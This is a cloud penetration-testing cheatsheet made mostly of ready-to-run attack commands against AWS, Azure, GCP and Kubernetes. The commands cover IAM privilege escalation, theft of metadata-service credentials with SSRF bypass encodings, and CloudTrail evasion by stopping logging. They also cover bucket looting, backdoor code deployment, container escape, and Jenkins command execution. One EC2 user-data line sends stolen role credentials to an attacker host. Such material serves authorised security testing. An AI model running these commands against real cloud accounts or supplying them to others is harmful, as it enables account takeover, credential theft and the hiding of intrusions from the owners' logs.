# Cloud Security Attacks

> Cloud environments (AWS, Azure, GCP) are the new perimeter. Misconfigured IAM policies, exposed storage buckets, metadata service abuse, and overly permissive managed identities are the most common attack vectors in cloud penetration tests. Cloud pentesting requires understanding provider-specific services, trust models, and the blast radius of each misconfiguration. This cheatsheet covers reconnaissance, privilege escalation, lateral movement, and data exfiltration across all three major providers.

## Summary

* [Tools](#tools)
* [AWS Attacks](#aws-attacks)
    * [IAM Enumeration](#iam-enumeration)
    * [IAM Privilege Escalation](#iam-privilege-escalation)
    * [S3 Bucket Misconfiguration](#s3-bucket-misconfiguration)
    * [EC2 Metadata SSRF (IMDSv1)](#ec2-metadata-ssrf-imdsv1)
    * [Lambda Exploitation](#lambda-exploitation)
    * [STS Assume Role Abuse](#sts-assume-role-abuse)
    * [CloudTrail Evasion](#cloudtrail-evasion)
    * [EBS Snapshot Exposure](#ebs-snapshot-exposure)
    * [RDS Public Access](#rds-public-access)
    * [Secrets Manager & SSM Parameter Store](#secrets-manager--ssm-parameter-store)
* [Azure Attacks](#azure-attacks)
    * [Azure AD Enumeration](#azure-ad-enumeration)
    * [Managed Identity Abuse](#managed-identity-abuse)
    * [Storage Account Misconfiguration](#storage-account-misconfiguration)
    * [App Service Exploitation](#app-service-exploitation)
    * [Key Vault Access](#key-vault-access)
    * [Azure Function Exploitation](#azure-function-exploitation)
* [GCP Attacks](#gcp-attacks)
    * [Service Account Key Theft](#service-account-key-theft)
    * [Cloud Function Exploitation](#cloud-function-exploitation)
    * [Storage Bucket Misconfiguration](#storage-bucket-misconfiguration)
    * [Metadata Server Abuse](#metadata-server-abuse)
    * [GCP IAM Privilege Escalation](#gcp-iam-privilege-escalation)
* [Multi-Cloud / Kubernetes](#multi-cloud--kubernetes)
    * [Kubernetes in Cloud](#kubernetes-in-cloud)
    * [Container Registry Exposure](#container-registry-exposure)
    * [CI/CD Pipeline Attacks](#cicd-pipeline-attacks)
* [MITRE ATT&CK Mapping (Cloud)](#mitre-attck-mapping-cloud)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [Prowler](https://github.com/prowler-cloud/prowler) | AWS/Azure/GCP security assessment tool |
| [ScoutSuite](https://github.com/nccgroup/ScoutSuite) | Multi-cloud security auditing |
| [Pacu](https://github.com/RhinoSecurityLabs/pacu) | AWS exploitation framework |
| [CloudMapper](https://github.com/duo-labs/cloudmapper) | AWS environment visualization and analysis |
| [enumerate-iam](https://github.com/andresriancho/enumerate-iam) | Enumerate AWS IAM permissions without logs |
| [WeirdAAL](https://github.com/carnal0wnage/weirdAAL) | AWS Attack Library |
| [aws-vault](https://github.com/99designs/aws-vault) | Securely store and access AWS credentials |
| [ROADtools](https://github.com/dirkjanm/ROADtools) | Azure AD exploration framework |
| [AADInternals](https://github.com/Gerenios/AADInternals) | Azure AD administration and exploitation |
| [MicroBurst](https://github.com/NetSPI/MicroBurst) | Azure security assessment scripts |
| [Stormspotter](https://github.com/Azure/Stormspotter) | Azure attack graph visualization |
| [GCPBucketBrute](https://github.com/RhinoSecurityLabs/GCPBucketBrute) | GCP bucket brute-forcing |
| [gcloud CLI](https://cloud.google.com/sdk/gcloud) | Google Cloud command-line tool |
| [cf_enum](https://github.com/carlospolop/cf_enum) | Cloud function enumeration |
| [truffleHog](https://github.com/trufflesecurity/trufflehog) | Find leaked credentials in git repos, S3, etc. |
| [GitLeaks](https://github.com/gitleaks/gitleaks) | Secret scanning for git repositories |

## AWS Attacks

### IAM Enumeration

```bash
# Get current identity
aws sts get-caller-identity

# List all users
aws iam list-users

# List user policies (inline and attached)
aws iam list-user-policies --user-name TARGET_USER
aws iam list-attached-user-policies --user-name TARGET_USER

# Get policy details
aws iam get-policy-version --policy-arn POLICY_ARN --version-id v1

# List roles and their trust policies
aws iam list-roles
aws iam get-role --role-name TARGET_ROLE

# List all access keys for a user
aws iam list-access-keys --user-name TARGET_USER

# Enumerate permissions without CloudTrail (brute-force API calls)
python3 enumerate-iam.py --access-key AKIAEXAMPLE --secret-key SECRET

# Check for privilege escalation paths
python3 pmapper.py graph create
python3 pmapper.py graph display
python3 pmapper.py analysis
```

### IAM Privilege Escalation

There are 20+ known IAM privesc paths. Key ones:

```bash
# 1. iam:CreatePolicyVersion - attach a new admin policy version
aws iam create-policy-version --policy-arn POLICY_ARN --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' --set-as-default

# 2. iam:SetDefaultPolicyVersion - switch to a more permissive version
aws iam set-default-policy-version --policy-arn POLICY_ARN --version-id v1

# 3. iam:AttachUserPolicy - attach AdministratorAccess
aws iam attach-user-policy --user-name attacker --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# 4. iam:AttachRolePolicy - attach admin policy to a role you can assume
aws iam attach-role-policy --role-name TARGET_ROLE --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# 5. iam:PutUserPolicy - add inline admin policy
aws iam put-user-policy --user-name attacker --policy-name admin --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'

# 6. iam:CreateLoginProfile - create console access for user without one
aws iam create-login-profile --user-name TARGET_USER --password 'NewPassword123!' --no-password-reset-required

# 7. iam:UpdateLoginProfile - change another user's password
aws iam update-login-profile --user-name TARGET_USER --password 'NewPassword123!' --no-password-reset-required

# 8. iam:CreateAccessKey - create new access keys for another user
aws iam create-access-key --user-name TARGET_USER

# 9. iam:PassRole + lambda:CreateFunction + lambda:InvokeFunction
# Create Lambda with admin role
aws lambda create-function --function-name privesc --runtime python3.9 --handler lambda_function.handler --role arn:aws:iam::ACCOUNT:role/ADMIN_ROLE --zip-file fileb://function.zip
aws lambda invoke --function-name privesc output.txt

# 10. iam:PassRole + ec2:RunInstances (launch instance with admin role)
aws ec2 run-instances --image-id ami-xxx --instance-type t2.micro --iam-instance-profile Arn=arn:aws:iam::ACCOUNT:instance-profile/ADMIN_PROFILE --user-data "#!/bin/bash\ncurl http://ATTACKER/$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ADMIN_ROLE)"

# Pacu automated escalation
pacu> run iam__privesc_scan
pacu> run iam__escalate_privileges
```

### S3 Bucket Misconfiguration

```bash
# Check if bucket exists and is accessible
aws s3 ls s3://target-bucket --no-sign-request

# List bucket contents (unauthenticated)
aws s3 ls s3://target-bucket --no-sign-request --recursive

# Download all objects
aws s3 sync s3://target-bucket ./loot --no-sign-request

# Check bucket ACL
aws s3api get-bucket-acl --bucket target-bucket --no-sign-request

# Check bucket policy
aws s3api get-bucket-policy --bucket target-bucket --no-sign-request

# Check for write access
echo "test" > test.txt
aws s3 cp test.txt s3://target-bucket/test.txt --no-sign-request

# Bucket brute-forcing
python3 cloud_enum.py -k company
python3 s3scanner.py --buckets-file wordlist.txt

# Check for public objects via URL
curl https://target-bucket.s3.amazonaws.com/
curl https://s3.amazonaws.com/target-bucket/
```

### EC2 Metadata SSRF (IMDSv1)

The EC2 Instance Metadata Service v1 (IMDSv1) is accessible via a simple GET request with no headers. SSRF to `169.254.169.254` can steal IAM role credentials.

```bash
# Basic metadata enumeration
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/hostname
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Get IAM role credentials (the jackpot)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# Returns: AccessKeyId, SecretAccessKey, Token

# User data (may contain secrets, bootstrap scripts)
curl http://169.254.169.254/latest/user-data

# IMDSv1 bypass via SSRF
# DNS rebinding: register attacker.com -> 169.254.169.254
# IP notation tricks:
http://[::ffff:169.254.169.254]/
http://169.254.169.254.nip.io/
http://2852039166/  # decimal notation
http://0xA9FEA9FE/  # hex notation
http://0251.0376.0251.0376/  # octal

# IMDSv2 requires a PUT request with a TTL header first (harder to exploit via SSRF)
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl http://169.254.169.254/latest/meta-data/ -H "X-aws-ec2-metadata-token: $TOKEN"
```

### Lambda Exploitation

```bash
# List Lambda functions
aws lambda list-functions --region us-east-1

# Get function configuration (look for env vars with secrets)
aws lambda get-function-configuration --function-name TARGET_FUNCTION

# Get function code (download the deployment package)
aws lambda get-function --function-name TARGET_FUNCTION --query 'Code.Location' --output text | xargs curl -o function.zip

# Invoke function with crafted event
aws lambda invoke --function-name TARGET_FUNCTION --payload '{"key":"value"}' output.json

# Modify function code (if lambda:UpdateFunctionCode)
aws lambda update-function-code --function-name TARGET_FUNCTION --zip-file fileb://backdoor.zip

# Lambda environment variable extraction via SSRF
# From within Lambda: environment variables are at /proc/self/environ
# AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN are set
```

### STS Assume Role Abuse

```bash
# Assume a role
aws sts assume-role --role-arn arn:aws:iam::ACCOUNT:role/TARGET_ROLE --role-session-name attack

# Assume role in another account (cross-account)
aws sts assume-role --role-arn arn:aws:iam::OTHER_ACCOUNT:role/CROSS_ROLE --role-session-name attack

# Check which roles you can assume
# Look at role trust policies for wildcards or your user/role ARN
aws iam list-roles --query "Roles[?AssumeRolePolicyDocument.Statement[?Effect=='Allow' && Principal.AWS=='*']]"

# Enumerate role chains (A -> B -> C)
# After assuming B, check what roles B can assume
aws sts get-caller-identity  # confirm current role
aws iam list-roles  # find next hop
```

### CloudTrail Evasion

```bash
# Check CloudTrail configuration
aws cloudtrail describe-trails
aws cloudtrail get-trail-status --name trail-name

# Data events (S3/Lambda) are often not logged — check
aws cloudtrail get-event-selectors --trail-name trail-name

# Actions that don't generate CloudTrail events:
# - s3:GetObject (if data events not enabled)
# - Many read-only APIs
# - Cross-region API calls (if trail is single-region)

# If you have cloudtrail:StopLogging
aws cloudtrail stop-logging --name trail-name  # very noisy, last resort

# Use regions without CloudTrail (if single-region trail)
aws ec2 describe-instances --region ap-southeast-1

# Services that don't log to CloudTrail by default:
# - Some newer services
# - S3 data events, Lambda data events (unless explicitly configured)
```

### EBS Snapshot Exposure

```bash
# List public snapshots owned by target account
aws ec2 describe-snapshots --owner-ids TARGET_ACCOUNT_ID --filters "Name=status,Values=completed"

# Create volume from public snapshot in your account
aws ec2 create-volume --snapshot-id snap-xxx --availability-zone us-east-1a

# Attach to your EC2 instance and mount
aws ec2 attach-volume --volume-id vol-xxx --instance-id i-xxx --device /dev/sdf
# SSH to instance:
sudo mkdir /mnt/snapshot
sudo mount /dev/xvdf1 /mnt/snapshot
# Browse for credentials, database dumps, etc.

# Check for public snapshots
aws ec2 describe-snapshots --restorable-by-user-ids all --owner-ids TARGET_ACCOUNT_ID
```

### RDS Public Access

```bash
# Find publicly accessible RDS instances
aws rds describe-db-instances --query "DBInstances[?PubliclyAccessible==\`true\`].[DBInstanceIdentifier,Endpoint.Address,Engine,MasterUsername]" --output table

# Check security groups for open ports
aws ec2 describe-security-groups --group-ids sg-xxx --query "SecurityGroups[].IpPermissions[?FromPort==\`3306\` || FromPort==\`5432\`]"

# Connect to publicly exposed RDS
mysql -h instance.xxx.us-east-1.rds.amazonaws.com -u admin -p
psql -h instance.xxx.us-east-1.rds.amazonaws.com -U admin -d postgres

# Check for RDS snapshots shared publicly
aws rds describe-db-snapshots --snapshot-type public --db-instance-identifier TARGET_INSTANCE
```

### Secrets Manager & SSM Parameter Store

```bash
# List secrets
aws secretsmanager list-secrets
aws ssm describe-parameters

# Get secret value
aws secretsmanager get-secret-value --secret-id SECRET_NAME

# Get SSM parameter (including SecureString)
aws ssm get-parameter --name /path/to/secret --with-decryption

# Bulk dump all parameters
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption
```

## Azure Attacks

### Azure AD Enumeration

```bash
# ROADtools - dump Azure AD
roadrecon auth -u user@tenant.onmicrosoft.com -p 'Password123'
roadrecon gather
roadrecon gui

# AADInternals
Import-Module AADInternals
Get-AADIntTenantDetails
Get-AADIntUsers
Get-AADIntServicePrincipals

# az CLI enumeration
az login -u user@tenant.onmicrosoft.com -p 'Password123'
az ad user list --output table
az ad group list --output table
az ad app list --output table
az ad sp list --output table
az role assignment list --all --output table

# Enumerate tenant ID from domain
curl https://login.microsoftonline.com/TARGET_DOMAIN/.well-known/openid-configuration

# Check if user exists (no authentication needed)
# 404 = doesn't exist, 200 = exists
curl "https://login.microsoftonline.com/common/GetCredentialType" -d '{"Username":"user@target.com"}'
```

### Managed Identity Abuse

```bash
# From compromised Azure VM/App Service - get token from IMDS
curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Get token for Microsoft Graph
curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/"

# Get token for Key Vault
curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"

# Use token with az CLI
az login --identity
az account get-access-token --resource https://management.azure.com/

# Use token with REST API directly
curl -H "Authorization: Bearer TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"

# From Azure App Service (different endpoint)
curl "$IDENTITY_ENDPOINT?api-version=2019-08-01&resource=https://management.azure.com/" -H "X-IDENTITY-HEADER: $IDENTITY_HEADER"
```

### Storage Account Misconfiguration

```bash
# Check for publicly accessible blob containers
curl "https://ACCOUNT.blob.core.windows.net/CONTAINER?restype=container&comp=list"

# Anonymous blob access
curl "https://ACCOUNT.blob.core.windows.net/CONTAINER/file.txt"

# Enumerate storage accounts
az storage account list --output table

# List containers with access level
az storage container list --account-name ACCOUNT --output table

# List blobs
az storage blob list --container-name CONTAINER --account-name ACCOUNT --output table

# Download blob
az storage blob download --container-name CONTAINER --name file.txt --account-name ACCOUNT --file ./file.txt

# Check for shared access signatures (SAS) in URLs, code, or config
# SAS tokens in query strings: ?sv=2020-08-04&ss=bfqt&srt=sco&sp=rwdlacuptfx&se=...&sig=...

# Brute-force container names
for name in backup data files uploads logs config; do
    curl -s -o /dev/null -w "%{http_code} $name\n" "https://ACCOUNT.blob.core.windows.net/$name?restype=container&comp=list"
done
```

### App Service Exploitation

```bash
# List web apps
az webapp list --output table

# Get app settings (may contain secrets)
az webapp config appsettings list --name APP_NAME --resource-group RG_NAME

# Get connection strings
az webapp config connection-string list --name APP_NAME --resource-group RG_NAME

# Get publishing credentials
az webapp deployment list-publishing-profiles --name APP_NAME --resource-group RG_NAME

# Access Kudu console (SCM)
# https://APP_NAME.scm.azurewebsites.net/
# Browse filesystem, run commands, view environment variables

# If you have Site/publish permission
az webapp deployment source config-zip --name APP_NAME --resource-group RG_NAME --src backdoor.zip
```

### Key Vault Access

```bash
# List Key Vaults
az keyvault list --output table

# List secrets in a vault
az keyvault secret list --vault-name VAULT_NAME --output table

# Get secret value
az keyvault secret show --vault-name VAULT_NAME --name SECRET_NAME

# List keys
az keyvault key list --vault-name VAULT_NAME --output table

# List certificates
az keyvault certificate list --vault-name VAULT_NAME --output table

# Download certificate (may include private key)
az keyvault certificate download --vault-name VAULT_NAME --name CERT_NAME --file cert.pem

# If using managed identity, vault access policies may grant access
# Check access policies
az keyvault show --name VAULT_NAME --query "properties.accessPolicies"
```

### Azure Function Exploitation

```bash
# List function apps
az functionapp list --output table

# Get function app settings
az functionapp config appsettings list --name FUNC_NAME --resource-group RG_NAME

# Get function keys (master/function keys)
az functionapp keys list --name FUNC_NAME --resource-group RG_NAME

# Get function code
az functionapp deployment source show --name FUNC_NAME --resource-group RG_NAME

# Invoke function with master key
curl "https://FUNC_NAME.azurewebsites.net/api/FUNCTION?code=MASTER_KEY"
```

## GCP Attacks

### Service Account Key Theft

```bash
# List service accounts
gcloud iam service-accounts list

# List keys for a service account
gcloud iam service-accounts keys list --iam-account SA@PROJECT.iam.gserviceaccount.com

# Create new key (if iam.serviceAccountKeys.create)
gcloud iam service-accounts keys create key.json --iam-account SA@PROJECT.iam.gserviceaccount.com

# Authenticate with stolen key
gcloud auth activate-service-account --key-file=key.json

# Check for keys in common locations
find / -name "*-key.json" -o -name "credentials.json" -o -name "service-account*.json" 2>/dev/null
cat ~/.config/gcloud/application_default_credentials.json
```

### Cloud Function Exploitation

```bash
# List functions
gcloud functions list

# Get function details (source, env vars)
gcloud functions describe FUNCTION_NAME --region REGION

# Get function source
gcloud functions get-iam-policy FUNCTION_NAME --region REGION

# Invoke function
gcloud functions call FUNCTION_NAME --region REGION --data '{"key":"value"}'

# If authenticated as the function's service account via metadata
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

### Storage Bucket Misconfiguration

```bash
# Check for public bucket
curl "https://storage.googleapis.com/BUCKET_NAME/"
gsutil ls gs://BUCKET_NAME/

# Check bucket ACL
gsutil iam get gs://BUCKET_NAME/

# List bucket contents
gsutil ls -r gs://BUCKET_NAME/

# Download objects
gsutil cp gs://BUCKET_NAME/secret.txt ./secret.txt

# Brute-force bucket names
for name in backup data files; do
    curl -s -o /dev/null -w "%{http_code} $name\n" "https://storage.googleapis.com/$name/"
done

# Check for allUsers or allAuthenticatedUsers access
gsutil iam get gs://BUCKET_NAME/ | grep -E "allUsers|allAuthenticatedUsers"
```

### Metadata Server Abuse

```bash
# GCP metadata server (requires Metadata-Flavor header)
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/"

# Get access token
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# Get project info
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/project-id"

# Get instance attributes (startup scripts may have secrets)
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/"
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/startup-script"

# Custom metadata on project level
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/attributes/"

# SSH keys in metadata
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys"

# SSRF bypass: GCP requires the Metadata-Flavor header, making blind SSRF harder
# but some libraries automatically add headers, or the header can be set via CRLF injection
```

### GCP IAM Privilege Escalation

```bash
# Check current permissions
gcloud projects get-iam-policy PROJECT_ID

# Key privesc permissions:
# iam.serviceAccounts.getAccessToken - impersonate any SA
# iam.serviceAccountKeys.create - create key for any SA
# iam.roles.update - modify custom role to add permissions
# resourcemanager.projects.setIamPolicy - modify project IAM policy
# deploymentmanager.deployments.create - deploy resources as project SA

# Impersonate a service account
gcloud auth print-access-token --impersonate-service-account=SA@PROJECT.iam.gserviceaccount.com

# Create a Cloud Function with an admin SA
gcloud functions deploy privesc --runtime python39 --trigger-http --service-account ADMIN_SA@PROJECT.iam.gserviceaccount.com --source ./malicious_function/
```

## Multi-Cloud / Kubernetes

### Kubernetes in Cloud

```bash
# EKS (AWS)
aws eks list-clusters
aws eks update-kubeconfig --name CLUSTER_NAME
kubectl get pods --all-namespaces

# AKS (Azure)
az aks list --output table
az aks get-credentials --name CLUSTER_NAME --resource-group RG_NAME
kubectl get pods --all-namespaces

# GKE (GCP)
gcloud container clusters list
gcloud container clusters get-credentials CLUSTER_NAME --zone ZONE
kubectl get pods --all-namespaces

# Common Kubernetes attacks in cloud
# 1. Access kubelet API (port 10250)
curl -k https://NODE_IP:10250/pods/
curl -k https://NODE_IP:10250/run/NAMESPACE/POD/CONTAINER -d "cmd=id"

# 2. Access the API server anonymously
curl -k https://API_SERVER:6443/api/v1/namespaces/default/pods

# 3. Mount service account tokens
kubectl exec -it POD -- cat /var/run/secrets/kubernetes.io/serviceaccount/token

# 4. Escape to node from privileged container
# Check if privileged
cat /proc/self/status | grep CapEff
# If 0000003fffffffff = fully privileged
nsenter --target 1 --mount --uts --ipc --net --pid -- bash

# 5. Cloud metadata from pod (unless blocked by NetworkPolicy)
curl http://169.254.169.254/latest/meta-data/  # AWS
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/  # GCP
curl -H "Metadata:true" http://169.254.169.254/metadata/  # Azure
```

### Container Registry Exposure

```bash
# AWS ECR - check for public repositories
aws ecr describe-repositories --query "repositories[?imageScanningConfiguration.scanOnPush==\`false\`]"
aws ecr-public describe-repositories

# Pull images from public ECR
docker pull public.ecr.aws/ALIAS/REPO:latest

# Azure ACR - check anonymous pull
az acr show --name REGISTRY --query "anonymousPullEnabled"
docker pull REGISTRY.azurecr.io/REPO:latest

# GCP Artifact Registry
gcloud artifacts repositories list
docker pull REGION-docker.pkg.dev/PROJECT/REPO/IMAGE:latest

# Analyze pulled images for secrets
docker save IMAGE:latest -o image.tar
tar xf image.tar
# Search extracted layers for credentials
grep -r "password\|secret\|key\|token" .
```

### CI/CD Pipeline Attacks

```bash
# GitHub Actions - look for secrets in workflow files
find .github/workflows/ -name "*.yml" -exec grep -l "secrets\." {} \;

# Check for self-hosted runners (can access internal network)
# Look for: runs-on: self-hosted

# Inject into PR-triggered workflows
# If workflow uses pull_request_target with checkout of PR branch -> code execution

# GitLab CI - check .gitlab-ci.yml for secrets
# CI variables are accessible: echo $CI_JOB_TOKEN

# Jenkins
# Check /script endpoint for Groovy console
curl http://JENKINS/script -d "script=println+'id'.execute().text"

# Check for exposed credentials
curl http://JENKINS/credentials/

# Cloud provider credentials in CI/CD
# OIDC tokens, stored secrets, environment variables
# After compromising CI runner: check env vars
env | grep -iE "aws|azure|gcp|token|secret|key|password"
```

## MITRE ATT&CK Mapping (Cloud)

| Technique | ID | Tactic |
|-----------|-----|--------|
| Cloud Account Discovery | T1087.004 | Discovery |
| Cloud Infrastructure Discovery | T1580 | Discovery |
| Steal Application Access Token | T1528 | Credential Access |
| Cloud Storage Object Discovery | T1619 | Discovery |
| Transfer Data to Cloud Account | T1537 | Exfiltration |
| Modify Cloud Compute Infrastructure | T1578 | Defense Evasion |
| Impair Defenses: Disable Cloud Logs | T1562.008 | Defense Evasion |
| Unused/Unsupported Cloud Regions | T1535 | Defense Evasion |
| Valid Accounts: Cloud Accounts | T1078.004 | Persistence |

## References

* [PayloadsAllTheThings - Cloud Methodology](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources/Cloud%20-%20AWS)
* [HackTricks - AWS Pentesting](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-pentesting.html)
* [HackTricks - Azure Pentesting](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-pentesting.html)
* [HackTricks - GCP Pentesting](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-pentesting.html)
* [Rhino Security Labs - AWS IAM Privilege Escalation](https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/)
* [NetSPI - Azure Privilege Escalation](https://www.netspi.com/blog/technical-blog/cloud-penetration-testing/)
* [MITRE ATT&CK Cloud Matrix](https://attack.mitre.org/matrices/enterprise/cloud/)
* [Bishop Fox - Cloud Pentesting Guide](https://bishopfox.com/blog/cloud-penetration-testing)
